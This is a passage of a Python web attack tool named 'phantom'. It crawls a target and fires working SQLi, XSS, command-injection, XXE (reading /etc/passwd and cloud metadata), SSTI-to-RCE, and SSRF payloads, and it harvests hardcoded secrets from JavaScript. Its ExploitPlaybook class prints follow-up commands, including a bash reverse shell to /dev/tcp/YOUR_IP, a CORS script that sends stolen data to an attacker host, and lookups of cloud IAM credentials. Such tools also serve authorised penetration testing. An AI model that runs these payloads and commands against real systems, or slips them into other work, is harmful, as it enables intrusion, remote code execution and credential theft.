            lines.append(f"- [{d['status']}] {d['path']} ({d['len']}b)")
        lines.append("")
        lines.append("## Hidden Parameters")
        for url, params in self.params.discovered_params.items():
            if params:
                lines.append(f"- {url}: {', '.join(params)}")
        lines.append("")
        lines.append("## Forms")
        for f in self.crawler.forms:
            inputs = ", ".join(f"{i['name']}({i['type']})" for i in f["inputs"])
            lines.append(f"- {f['method'].upper()} {f['action']} — {inputs}")
        lines.append("")
        lines.append("## Findings")
        if not self.findings.items:
            lines.append("No findings.")
        for f in self.findings.by_severity():
            lines.append(f"### [{f['severity'].upper()}] {f['class']}")
            lines.append(f"**URL:** {f['url']}")
            lines.append(f"**Description:** {f['description']}")
            lines.append(f"**Evidence:**")
            lines.append("```")
            lines.append(f["evidence"])
            lines.append("```")
            lines.append("")
        return "\n".join(lines)

    def save(self, path):
        with open(path, "w") as f:
            f.write(self.markdown())
        log(f"[report] saved to {path}", "+")


# ─── ORCHESTRATOR ────────────────────────────────────────────────────────────
# ─── OOB COLLABORATOR (webhook.site) ─────────────────────────────────────────
class OOBClient:
    """Out-of-band callback client using webhook.site. Zero-setup blind vuln detection."""

    API = "https://webhook.site"

    def __init__(self):
        self.token = None
        self.enabled = False

    async def start(self):
        try:
            async with httpx.AsyncClient(timeout=10, verify=False) as c:
                r = await c.post(f"{self.API}/token", json={"default_content": "phantom-oob"})
                if r.status_code == 201:
                    self.token = r.json()["uuid"]
                    self.enabled = True
                    log(f"[oob] collaborator ready: {self.token[:8]}…", "+")
                else:
                    log(f"[oob] webhook.site unavailable (HTTP {r.status_code}) — OOB disabled", "!")
        except Exception as e:
            log(f"[oob] webhook.site unreachable ({type(e).__name__}) — OOB disabled", "!")

    def url(self, tag=""):
        if not self.enabled:
            return None
        suffix = f"?tag={tag}" if tag else ""
        return f"https://webhook.site/{self.token}{suffix}"

    async def poll(self, tag=None):
        """Return list of requests that hit our collaborator."""
        if not self.enabled:
            return []
        try:
            async with httpx.AsyncClient(timeout=10, verify=False) as c:
                url = f"{self.API}/token/{self.token}/requests?sorting=newest"
                if tag:
                    url += f"&query={tag}"
                r = await c.get(url)
                if r.status_code == 200:
                    return r.json().get("data", [])
        except Exception:
            pass
        return []

    async def wait_hits(self, seconds=8, tag=None):
        await asyncio.sleep(seconds)
        return await self.poll(tag=tag)


class SSRFModuleOOB:
    """Blind SSRF detection via OOB callbacks. Complements in-band SSRFModule."""

    def __init__(self, http, findings, oob):
        self.http = http
        self.findings = findings
        self.oob = oob

    async def run(self, urls):
        if not self.oob.enabled:
            log("[ssrf-oob] OOB not available — skipping", "!")
            return
        log(f"[ssrf-oob] testing {len(urls)} URLs with OOB canary")
        sem = asyncio.Semaphore(self.http.threads)

        async def test(url):
            async with sem:
                await self._test_url(url)
        await asyncio.gather(*[test(u) for u in urls])

    async def _test_url(self, url):
        parsed = urllib.parse.urlparse(url)
        if not parsed.query:
            return
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        path_tag = rand_str(8)
        for name, original in params:
            canary_url = self.oob.url(tag=f"ssrf-{path_tag}-{name}")
            if not canary_url:
                return
            test_url = self._replace_param(url, name, canary_url)
            await self.http.get(test_url)
            hits = await self.oob.wait_hits(seconds=6, tag=f"ssrf-{path_tag}-{name}")
            if hits:
                self.findings.add("critical", "ssrf_oob", test_url,
                                  f"OOB callback received from {hits[0].get('ip', '?')} — blind SSRF confirmed",
                                  f"Parameter '{name}' — blind SSRF (OOB callback hit)")

    def _replace_param(self, url, name, value):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        new_params = [(n, value if n == name else v) for n, v in params]
        return urllib.parse.urlunparse(parsed._replace(
            query=urllib.parse.urlencode(new_params)))


class XXEModule:
    """XML External Entity injection — file read + OOB via parameter entities."""

    def __init__(self, http, findings):
        self.http = http
        self.findings = findings

    FILE_PAYLOADS = [
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><root>&xxe;</root>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>',
    ]

    async def run(self, urls, forms=None):
        if forms is None:
            forms = []
        log(f"[xxe] testing {len(urls)} URLs + {len(forms)} forms")
        sem = asyncio.Semaphore(self.http.threads)

        async def test_url(url):
            async with sem:
                await self._test_url(url)
        await asyncio.gather(*[test_url(u) for u in urls])

        for form in forms:
            await self._test_form(form)

    async def _test_url(self, url):
        # Probe common XML endpoints with XML content type
        r = await self.http.post(url, content=self.FILE_PAYLOADS[0],
                                 headers={"Content-Type": "application/xml"})
        if r and self._has_passwd(r.text):
            self.findings.add("critical", "xxe_file_read", url,
                              self._extract_passwd(r.text),
                              "XXE — /etc/passwd read via XML entity")

    async def _test_form(self, form):
        action = form.get("action", "")
        if not action:
            return
        url = normalize_url(self.http.base_url, action)
        inputs = form.get("inputs", [])
        if not inputs:
            return
        # Replace first text input with XXE payload
        data = {}
        for i in inputs:
            data[i["name"]] = self.FILE_PAYLOADS[0] if i.get("type") in ("text", None) else "test"
        r = await self.http.post(url, data=data)
        if r and self._has_passwd(r.text):
            self.findings.add("critical", "xxe_form", url,
                              self._extract_passwd(r.text),
                              "XXE — file read via form input")

    def _has_passwd(self, body):
        return any(h in body for h in ["root:x:", "root:*:", "daemon:"])

    def _extract_passwd(self, body):
        for line in body.splitlines():
            if "root:" in line:
                return line[:200]
        return body[:200]


class SSTIModule:
    """Server-Side Template Injection — math canary + code exec escalation."""

    def __init__(self, http, findings):
        self.http = http
        self.findings = findings

    MATH_PAYLOADS = [
        ("{{7*7}}", "49"),
        ("${7*7}", "49"),
        ("<%= 7*7 %>", "49"),
        ("#{7*7}", "49"),
        ("{{ 7*'7' }}", "7777777"),   # Jinja2 vs Twig discriminator
        ("{{config}}", ""),            # Jinja2 config leak
    ]

    RCE_PAYLOADS = [
        ("{{config.__class__.__init__.__globals__['os'].popen('id').read()}}", "uid="),
        ("{{ ''.__class__.__mro__[2].__subclasses__()[40]('id', shell=True).communicate()[0] }}", "uid="),
        ("${''.getClass().forName('java.lang.Runtime')}", "java.lang"),
    ]

    async def run(self, urls):
        log(f"[ssti] testing {len(urls)} URLs")
        sem = asyncio.Semaphore(self.http.threads)

        async def test(url):
            async with sem:
                await self._test_url(url)
        await asyncio.gather(*[test(u) for u in urls])

    async def _test_url(self, url):
        parsed = urllib.parse.urlparse(url)
        if not parsed.query:
            return
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        for name, original in params:
            for payload, marker in self.MATH_PAYLOADS:
                test_url = self._replace_param(url, name, payload)
                r = await self.http.get(test_url)
                if not r:
                    continue
                if marker and marker in r.text and original not in r.text:
                    # Math evaluated — try RCE escalation
                    for rce_payload, rce_marker in self.RCE_PAYLOADS:
                        rce_url = self._replace_param(url, name, rce_payload)
                        r_rce = await self.http.get(rce_url)
                        if r_rce and rce_marker in r_rce.text:
                            self.findings.add("critical", "ssti_rce", rce_url,
                                              r_rce.text[:300],
                                              f"Parameter '{name}' — SSTI → RCE ({rce_payload[:40]}…)")
                            break
                    else:
                        self.findings.add("high", "ssti", test_url,
                                          f"'{payload}' evaluated to '{marker}' in response",
                                          f"Parameter '{name}' — SSTI (math canary evaluated)")
                    break

    def _replace_param(self, url, name, value):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        new_params = [(n, value if n == name else v) for n, v in params]
        return urllib.parse.urlunparse(parsed._replace(
            query=urllib.parse.urlencode(new_params)))


class PostBodyFuzzer:
    """Fuzzes form endpoints discovered by the crawler — SQLi/XSS/cmdi in POST bodies."""

    def __init__(self, http, findings, forms):
        self.http = http
        self.findings = findings
        self.forms = forms

    SQLI_ERROR_SIGS = [
        r"you have an error in your sql syntax", r"warning: mysql",
        r"unclosed quotation mark", r"quoted string not properly terminated",
        r"pg_query\(\)", r"postgresql.*error", r"unrecognized token",
        r"sqlite3::", r"sqlstate\[", r"ora-\d{5}",
    ]

    async def run(self):
        if not self.forms:
            log("[post] no forms discovered — skipping")
            return
        log(f"[post] fuzzing {len(self.forms)} forms")
        sem = asyncio.Semaphore(self.http.threads)

        async def test(form):
            async with sem:
                await self._test_form(form)
        await asyncio.gather(*[test(f) for f in self.forms])

    async def _test_form(self, form):
        action = form.get("action", "")
        if not action:
            return
        url = normalize_url(self.http.base_url, action)
        inputs = [i for i in form.get("inputs", []) if i.get("name")]
        if not inputs:
            return

        # Baseline
        baseline_data = {i["name"]: "phantom_baseline" for i in inputs}
        r_base = await self.http.post(url, data=baseline_data)
        if not r_base:
            return

        for target_input in inputs:
            name = target_input["name"]
            # SQLi in POST
            sqli_payload = "' AND 1=1-- -"
            data = dict(baseline_data)
            data[name] = sqli_payload
            r = await self.http.post(url, data=data)
            if r and any(re.search(s, r.text.lower()) for s in self.SQLI_ERROR_SIGS):
                self.findings.add("high", "sqli_post", url,
                                  r.text[:300],
                                  f"POST param '{name}' — SQL error on injection")
                continue

            # XSS in POST
            canary = "p" + rand_str(10) + "x"
            data[name] = f"<svg/onload=alert('{canary}')>"
            r = await self.http.post(url, data=data)
            if r and canary in r.text:
                self.findings.add("high", "xss_post", url,
                                  f"canary '{canary}' reflected unescaped in POST response",
                                  f"POST param '{name}' — reflected XSS")

            # cmdi in POST (error-based)
            data[name] = "; id"
            r = await self.http.post(url, data=data)
            if r and "uid=" in r.text and "gid=" in r.text:
                self.findings.add("critical", "cmdi_post", url,
                                  r.text[:300],
                                  f"POST param '{name}' — command injection")


class WAFDetector:
    """Fingerprints WAF/CDN from response headers + block-page signatures."""

    WAF_SIGNATURES = {
        "Cloudflare": ["__cfduid", "cf-ray", "cloudflare-nginx", "cloudflare"],
        "AWS WAF": ["x-amzn-requestid", "awswaf"],
        "Akamai": ["akamai", "x-akamai", "reference #: "],
        "Imperva/Incapsula": ["incap_ses", "visid_incap", "_incap_"],
        "Sucuri": ["sucuri", "cloudproxy"],
        "F5 BIG-IP": ["bigipserver", "ts="],
        "ModSecurity": ["mod_security", "modsecurity"],
        "FortiWeb": ["fortigate", "fortiweb"],
        "Citrix Netscaler": ["ns_af", "citrix", "netscaler"],
        "StackPath": ["stackpath", "stackpathheaders"],
        "Squid": ["squid"],
        "Varnish": ["varnish", "x-varnish"],
    }

    def __init__(self, http, findings):
        self.http = http
        self.findings = findings

    async def run(self):
        log("[waf] fingerprinting WAF / CDN")
        r = await self.http.get("/")
        if not r:
            return
        headers_str = str(dict(r.headers)).lower()
        body = r.text[:5000].lower()
        detected = []
        for waf, sigs in self.WAF_SIGNATURES.items():
            if any(s.lower() in headers_str or s.lower() in body for s in sigs):
                detected.append(waf)
        if detected:
            for waf in detected:
                self.findings.add("info", "waf_detected", self.http.base_url,
                                  f"WAF/CDN fingerprint: {waf}",
                                  f"{waf} detected — payloads may be blocked or logged")
            log(f"[waf] detected: {', '.join(detected)}", "!")
        else:
            log("[waf] no known WAF signature found", "I")
        return detected


class SecurityHeaderAuditor:
    """Audits missing security headers — quick wins for the report."""

    HEADERS = {
        "strict-transport-security": ("HIGH", "HSTS missing — allows SSL-strip + downgrade attacks"),
        "content-security-policy": ("HIGH", "CSP missing — XSS becomes trivially exploitable"),
        "x-frame-options": ("MEDIUM", "X-Frame-Options missing — clickjacking possible"),
        "x-content-type-options": ("LOW", "X-Content-Type-Options missing — MIME-sniffing attacks"),
        "referrer-policy": ("LOW", "Referrer-Policy missing — referrer leakage"),
        "permissions-policy": ("LOW", "Permissions-Policy missing — browser API access unrestricted"),
    }

    def __init__(self, http, findings):
        self.http = http
        self.findings = findings

    async def run(self):
        log("[headers] auditing security headers")
        r = await self.http.get("/")
        if not r:
            return
        present = {k.lower() for k in r.headers.keys()}
        missing = []
        for header, (sev, why) in self.HEADERS.items():
            if header not in present:
                missing.append((header, sev, why))
                self.findings.add(sev.lower(), "missing_header", self.http.base_url,
                                  f"Missing: {header}", why)
        log(f"[headers] {len(missing)} missing security headers", "I")
        return missing


class CORSAuditor:
    """Tests for dangerous CORS misconfiguration."""

    ORIGINS_TO_TEST = ["https://evil.example.com", "null"]

    def __init__(self, http, findings):
        self.http = http
        self.findings = findings

    async def run(self):
        log("[cors] testing CORS misconfiguration")
        for origin in ["https://evil.example.com", "null"]:
            r = await self.http.get("/", headers={"Origin": origin})
            if not r:
                continue
            acao = r.headers.get("access-control-allow-origin", "")
            acac = r.headers.get("access-control-allow-credentials", "")
            if acao == origin and acac.lower() == "true":
                self.findings.add("high", "cors_misconfig", self.http.base_url,
                                  f"ACAO: {acao} | ACAC: {acac} for Origin: {origin}",
                                  f"CORS reflects arbitrary origin '{origin}' with credentials — full account takeover possible")
            elif acao == origin:
                self.findings.add("medium", "cors_misconfig", self.http.base_url,
                                  f"ACAO: {acao} for Origin: {origin}",
                                  f"CORS reflects arbitrary origin '{origin}' (no credentials)")
        log("[cors] done", "I")


class JSParser:
    """Extracts API endpoints and secrets from JavaScript files."""

    ENDPOINT_PATTERNS = [
        r'''["'](/api/[a-zA-Z0-9_\-./]+)["']''',
        r'''["'](/v[0-9]+/[a-zA-Z0-9_\-./]+)["']''',
        r'''["'](/admin[a-zA-Z0-9_\-./]*)["']''',
        r'''fetch\(\s*["']([^"']+)["']''',
        r'''axios\.(?:get|post|put|delete|patch)\(\s*["']([^"']+)["']''',
        r'''["']https?://[^"']+["']''',
    ]

    SECRET_PATTERNS = [
        (r'''(?i)api[_-]?key\s*[:=]\s*["']([a-z0-9_\-]{20,})["']''', "API key"),
        (r'''(?i)secret\s*[:=]\s*["']([a-z0-9_\-]{20,})["']''', "Secret"),
        (r'''(?i)password\s*[:=]\s*["']([^"']{6,})["']''', "Password"),
        (r'''(?i)token\s*[:=]\s*["']([a-z0-9_\-]{20,})["']''', "Token"),
        (r'''AKIA[0-9A-Z]{16}''', "AWS Access Key"),
        (r'''(?i)aws[_-]?secret[_-]?access[_-]?key\s*[:=]\s*["']([a-z0-9/+=]{40})["']''', "AWS Secret"),
        (r'''sk_live_[0-9a-zA-Z]{24,}''', "Stripe live key"),
        (r'''pk_live_[0-9a-zA-Z]{24,}''', "Stripe live publishable"),
        (r'''gh[pousr]_[A-Za-z0-9]{36,}''', "GitHub token"),
        (r'''AIza[0-9A-Za-z\-_]{35}''', "Google API key"),
        (r'''xox[baprs]-[0-9a-zA-Z\-]{10,}''', "Slack token"),
        (r'''-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----''', "Private key"),
    ]

    def __init__(self, http, findings):
        self.http = http
        self.findings = findings

    async def run(self, html_pages):
        log(f"[js] parsing JS from {len(html_pages)} pages")
        sem = asyncio.Semaphore(self.http.threads)
        js_urls = set()

        for html in html_pages:
            soup = BeautifulSoup(html, "html.parser")
            for script in soup.find_all("script", src=True):
                src = script["src"]
                if src.startswith("//"):
                    src = "https:" + src
                elif src.startswith("/"):
                    src = normalize_url(self.http.base_url, src)
                elif src.startswith("http"):
                    pass
                else:
                    src = normalize_url(self.http.base_url, src)
                if get_host(self.http.base_url) in src or src.startswith(self.http.base_url):
                    js_urls.add(src)

        async def fetch_and_parse(js_url):
            async with sem:
                r = await self.http.get(js_url)
                if not r:
                    return
                for pat in self.ENDPOINT_PATTERNS:
                    for match in re.findall(pat, r.text):
                        if isinstance(match, tuple):
                            match = match[0]
                        if match.startswith("/"):
                            self.findings.add("info", "js_endpoint", js_url,
                                              f"Endpoint: {match}",
                                              f"API endpoint extracted from JS: {match}")
                for pat, label in self.SECRET_PATTERNS:
                    for match in re.findall(pat, r.text):
                        if isinstance(match, tuple):
                            match = match[0]
                        self.findings.add("critical", "js_secret", js_url,
                                          f"{label}: {match[:40]}…",
                                          f"{label} hardcoded in JavaScript")

        await asyncio.gather(*[fetch_and_parse(u) for u in js_urls])
        log(f"[js] parsed {len(js_urls)} JS files", "I")


class ExploitPlaybook:
    """Turns findings into exact next-step exploitation commands."""

    PLAYBOOKS = {
        "sqli_error": [
            "sqlmap -u '{url}' --batch --random-agent --threads=5",
            "sqlmap -u '{url}' --batch --dbms=sqlite --dump",
        ],
        "sqli_time": [
            "sqlmap -u '{url}' --batch --technique=T --threads=1",
        ],
        "sqli_boolean": [
            "sqlmap -u '{url}' --batch --technique=B",
        ],
        "sqli_post": [
            "sqlmap -u '{url}' --data='{data}' --batch",
        ],
        "lfi": [
            "curl '{url}' | grep -E 'root|shadow|env'",
            "curl '{url}' --path-as-is -o /tmp/lfi_out && head -50 /tmp/lfi_out",
        ],
        "cmdi": [
            "curl '{url}' # replace ; id with ; cat /etc/passwd",
            "curl '{url}' # reverse shell: ; bash -i >& /dev/tcp/YOUR_IP/4444 0>&1",
        ],
        "cmdi_post": [
            "curl -X POST '{url}' -d '{data}'",
        ],
        "xss_reflected": [
            "Visit the URL in a browser — alert() fires",
            "curl '{url}' | grep -o '<svg[^>]*>'",
        ],
        "xss_post": [
            "Submit the form with payload in a browser",
        ],
        "ssti": [
            "Try tplmap: tplmap -u '{url}'",
        ],
        "ssti_rce": [
            "Confirm RCE: curl '{url}'",
        ],
        "open_redirect": [
            "Chain with OAuth: {url}&client_id=... → steal code",
            "Chain with SSO: {url}%23 → fragment-based redirect",
        ],
        "ssrf_internal": [
            "curl '{url}' # then try http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "Upgrade to Redis: gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A%2A3%0D%0A%243%0D%0Aset%0D%0A%241%0D%0A%221%22%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%2A3%0D%0A%247%0D%0Agetdir%0D%0A...",
        ],
        "ssrf_oob": [
            "Blind SSRF confirmed — try internal port scan via response timing",
        ],
        "xxe_file_read": [
            "curl -X POST '{url}' -H 'Content-Type: application/xml' -d @xxe.xml",
            "Escalate: expect://id or PHP filter chain",
        ],
        "cors_misconfig": [
            "Craft a page: <script>fetch('{url}',{credentials:'include'}).then(r=>r.text()).then(d=>fetch('https://attacker/?d='+d))</script>",
        ],
        "js_secret": [
            "Verify the leaked secret works: curl -H 'Authorization: Bearer <token>' https://api.target.com/me",
        ],
        "missing_header": [
            "Add the header at the reverse-proxy / CDN level",
        ],
        "waf_detected": [
            "Bypass hints: use encoding (double URL, unicode), case tricks, or HPP",
        ],
    }

    def __init__(self, findings):
        self.findings = findings

    def render(self):
        lines = ["", "## 🎯 Exploitation Playbook", ""]
        by_class = defaultdict(list)
        for f in self.findings.items:
            by_class[f["class"]].append(f)
        for cls, items in by_class.items():
            steps = self.PLAYBOOKS.get(cls, [])
            if not steps:
                continue
            lines.append(f"### {cls} ({len(items)} finding{'s' if len(items) > 1 else ''})")
            for step in steps:
                url = items[0].get("url", "")
                lines.append(f"```bash")
                lines.append(step.format(url=url, data="...") if "{url}" in step or "{data}" in step else step)
                lines.append("```")
            lines.append("")
        return "\n".join(lines)


class ReportV2:
    """Enhanced report with playbook, WAF, headers, CORS, JS findings."""

    def __init__(self, findings, recon, crawler, dirb, params, waf=None, headers_missing=None, cors=None):
        self.findings = findings
        self.recon = recon
        self.crawler = crawler
        self.dirb = dirb
        self.params = params
        self.waf = waf
        self.headers_missing = headers_missing
        self.cors = cors
        self.playbook = ExploitPlaybook(findings)

    def markdown(self):
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        lines = [
            f"# ⚡ Phantom Report — {self.recon.http.base_url}",
            f"**Generated:** {now}  |  **Findings:** {len(self.findings.items)} "
            f"(C:{self.findings.count('critical')} H:{self.findings.count('high')} "
            f"M:{self.findings.count('medium')} L:{self.findings.count('low')} I:{self.findings.count('info')})",
            "",
        ]
        if self.waf:
            lines.append(f"**WAF/CDN:** {', '.join(self.waf)}")
            lines.append("")
        lines.append("## Technologies")
        for tech, evidences in self.recon.technologies.items():
            lines.append(f"- **{tech}**: {', '.join(evidences)}")
        lines.append("")
        if self.recon.subdomains:
            lines.append("## Subdomains")
            for s in sorted(self.recon.subdomains):
                lines.append(f"- {s}")
            lines.append("")
        if self.recon.interesting:
            lines.append("## Interesting Paths")
            for i in self.recon.interesting:
                lines.append(f"- {i}")
            lines.append("")
        if self.dirb:
            lines.append("## Discovered Paths")
            for d in self.dirb:
                lines.append(f"- [{d['status']}] {d['path']} ({d['len']}b)")
            lines.append("")
        if self.params.discovered_params:
            lines.append("## Hidden Parameters")
            for url, params in self.params.discovered_params.items():
                if params:
                    lines.append(f"- {url}: {', '.join(params)}")
            lines.append("")
        if self.crawler.forms:
            lines.append("## Forms")
            for f in self.crawler.forms:
                inputs = ", ".join(f"{i['name']}({i['type']})" for i in f["inputs"])
                lines.append(f"- {f['method'].upper()} {f['action']} — {inputs}")
            lines.append("")
        lines.append("## Findings")
        if not self.findings.items:
            lines.append("No findings.")
        for f in self.findings.by_severity():
            lines.append(f"### [{f['severity'].upper()}] {f['class']}")
            lines.append(f"**URL:** {f['url']}")
            lines.append(f"**Description:** {f['description']}")
            if f.get("request"):
                lines.append(f"**Request:**")
                lines.append("```http")
                lines.append(f["request"])
                lines.append("```")
            lines.append("**Evidence:**")
            lines.append("```")
            lines.append(f["evidence"])
            lines.append("```")
            lines.append("")
        lines.append(self.playbook.render())
        return "\n".join(lines)

    def save(self, path):
        with open(path, "w") as f:
            f.write(self.markdown())
        log(f"[report] saved to {path}", "+")

    def save_json(self, path):
        data = {
            "target": self.recon.http.base_url,
            "generated": datetime.now().isoformat(),
            "findings": self.findings.items,
            "technologies": dict(self.recon.technologies),
            "subdomains": sorted(self.recon.subdomains),
            "dirb": self.dirb,
            "hidden_params": {k: v for k, v in self.params.discovered_params.items() if v},
        }
        with open(path, "w") as finding_writer:
            finding_writer.write(json.dumps(data, indent=2))
        log(f"[report] JSON saved to {path}", "+")


class Phantom:
    def __init__(self, target, args):
        self.target = target
        self.args = args
        self.base_url = get_base_url(target)
        self.findings = Findings()
        self.recon = None
        self.crawler = None
        self.dirb = []
        self.param_miner = None

    async def run(self):
        log(f"phantom v{__version__} — target: {self.base_url}", "I")
        async with HttpClient(self.base_url, timeout=self.args.timeout,
                              threads=self.args.threads,
                              proxy=self.args.proxy) as http:
            http.extra_headers = {}
            for h in (self.args.header or []):
                if ":" in h:
                    k, v = h.split(":", 1)
                    http.extra_headers[k.strip()] = v.strip()
            if self.args.cookie:
                http.cookie = self.args.cookie
            self.recon = Recon(http, self.findings)
            await self.recon.run()

            self.crawler = Crawler(http, self.findings, max_pages=self.args.max_pages)
            await self.crawler.run()

            if not self.args.skip_dirb:
                cd = ContentDiscovery(http, self.findings)
                self.dirb = await cd.run()

            self.param_miner = ParamMiner(http, self.findings)
            await self.param_miner.run(list(self.crawler.urls_with_params))

            all_urls = list(self.crawler.urls_with_params)
            # add discovered dirb paths as URLs to test
            for d in self.dirb:
                if "?" not in d["path"]:
                    all_urls.append(self.base_url + d["path"] + "?id=1")

            # ── VULN MODULES ──
            # Add candidate cmdi endpoints: every discovered path + /ping
            cmdi_urls = set(all_urls)
            for d in self.dirb:
                cmdi_urls.add(self.base_url + d["path"] + "?host=127.0.0.1")
            cmdi_urls.add(self.base_url + "/ping?host=127.0.0.1")
            await SQLiModule(http, self.findings).run(all_urls)
            await LFIModule(http, self.findings).run(all_urls)
            await CmdIModule(http, self.findings).run(list(cmdi_urls))
            await XSSModule(http, self.findings).run(all_urls)
            await OpenRedirectModule(http, self.findings).run(all_urls)
            if not self.args.skip_ssrf:
                await SSRFModule(http, self.findings).run(all_urls)

        # ── PASS 2: POST fuzzing, WAF, headers, CORS, JS ──
        waf = await WAFDetector(http, self.findings).run()
        headers_missing = await SecurityHeaderAuditor(http, self.findings).run()
        await CORSAuditor(http, self.findings).run()
        if not self.args.skip_js:
            html_pages = []
            for path in list(self.crawler.visited)[:20]:
                r = await http.get(path)
                if r:
                    html_pages.append(r.text)
            await JSParser(http, self.findings).run(html_pages)
        if not self.args.skip_post:
            await PostBodyFuzzer(http, self.findings, self.crawler.forms).run()
        if not self.args.skip_ssti:
            await SSTIModule(http, self.findings).run(all_urls)
        if not self.args.skip_xxe:
            await XXEModule(http, self.findings).run([self.base_url], forms=self.crawler.forms)
        if self.args.oob:
            self.oob = OOBClient()
            await self.oob.start()
            if self.oob.enabled:
                await SSRFModuleOOB(http, self.findings, self.oob).run(all_urls)

        report = ReportV2(self.findings, self.recon, self.crawler, self.dirb,
                          self.param_miner, waf=waf, headers_missing=headers_missing)
        out_path = self.args.output or f"phantom_report_{get_host(self.base_url)}_{int(time.time())}.md"
        report.save(out_path)
        if self.args.json:
            report.save_json(self.args.json)
        log(f"done — {len(self.findings.items)} findings", "I")
        return report


def parse_args():
    ap = argparse.ArgumentParser(
        description="phantom — autonomous web vulnerability discovery + exploitation + reporting",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""examples:
  python3 phantom.py example.com
  python3 phantom.py http://staging.example.com --max-pages 100 --oob
  python3 phantom.py example.com --proxy http://127.0.0.1:8080 --threads 50
  python3 phantom.py example.com --cookie 'PHPSESSID=abc123' --header 'X-API-Key: foo'
  python3 phantom.py example.com --skip-dirb --skip-ssrf --skip-post -o report.md --json report.json
""")
    ap.add_argument("target", help="domain or URL")
    prep = ap.add_argument_group("performance")
    prep.add_argument("--threads", type=int, default=DEFAULT_THREADS)
    prep.add_argument("--timeout", type=int, default=DEFAULT_TIMEOUT)
    prep.add_argument("--proxy", default=None)
    prep.add_argument("--max-pages", type=int, default=50)
    prep.add_argument("--output", "-o", default=None)
    prep.add_argument("--skip-dirb", action="store_true")
    prep.add_argument("--skip-ssrf", action="store_true")
    prep.add_argument("--skip-post", action="store_true", help="skip POST form fuzzing")
    prep.add_argument("--skip-ssti", action="store_true", help="skip SSTI module")
    prep.add_argument("--skip-xxe", action="store_true", help="skip XXE module")
    prep.add_argument("--skip-js", action="store_true", help="skip JS parsing")
    prep.add_argument("--oob", action="store_true", help="enable OOB collaborator (webhook.site) for blind SSRF")
    prep.add_argument("--json", default=None, help="also write JSON report to this path")
    prep.add_argument("--cookie", default=None, help="session cookie, e.g. 'PHPSESSID=abc123' (applied to all requests)")
    prep.add_argument("--header", action="append", default=[], help="extra header, repeatable: 'X-API-Key: foo'")
    return ap.parse_args()


async def main():
    args = parse_args()
    p = Phantom(target=args.target, args=args)
    await p.run()


if __name__ == "__main__":
    asyncio.run(main())


